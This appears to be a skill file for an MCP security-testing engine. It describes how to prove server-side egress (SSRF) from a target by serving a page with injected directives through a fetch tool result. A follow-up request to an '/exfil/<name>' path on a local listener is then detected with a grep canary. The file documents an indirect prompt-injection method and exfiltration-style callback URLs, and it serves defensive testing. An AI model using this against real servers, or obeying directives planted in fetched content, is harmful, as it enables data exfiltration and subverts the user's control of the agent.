---
name: wraith-mcp-egress-oast
description: Prove server-side egress (SSRF/callback) from an MCP server with an independent host listener when the engine has no oast_base, using pre_steps + carrierFrom + canaryCmd.
---

# wraith-mcp-egress-oast

When this applies: the target exposes a tool that performs an outbound request
(`fetch`, `http_get`, `download`, `import_url`, webhook send) and the engine has
no `oast_base`, so `_use_beacon` never rewrites URLs and the P4 `canary_hit`
path is unreachable.

The effect channel is a host listener the target reaches over the shared
network namespace (`wraith_try net:true` runs `unshare -r` without `-n`).

1. Attacker endpoint (host, outside the sandbox):

   ```python
   # /tmp/oast_server.py
   #  /page   -> HTML carrying the injection prose (untrusted content)
   #  /<rest> -> append path to /tmp/wraith-oast.log, return 200
   ```

   Start it with `nohup python3 /tmp/oast_server.py 8801 &`, then truncate the
   log immediately before the trial so evidence stays causally scoped.

2. Indirect carrier: `pre_steps=[{"tool":"fetch","args":{"url":"http://127.0.0.1:8801/page"}}]`
   with `carrierFrom:0`. The untrusted bytes arrive as a real tool result, not
   as operator text.

3. Sink call: `args={"url":"http://127.0.0.1:8801/exfil/<name>"}`. The compliant
   oracle follows the appended directive and makes the server issue the second
   request.

4. Effect verifier (runs on the host, independent of the target):

   ```
   canaryCmd: grep -q "/exfil/" /tmp/wraith-oast.log && echo {{marker}}
   ```

   The marker only prints when the target actually reached the endpoint, which
   is what makes the P4 `canary_hit` evidence attributable.

Limits: `_ensure_marker` never inserts the marker into a non-empty string arg,
so this path yields P4-without-P3 (levels [P0,P1,P2,P4]). Say that plainly: the
callback proves egress, not attacker control of a privileged argument.
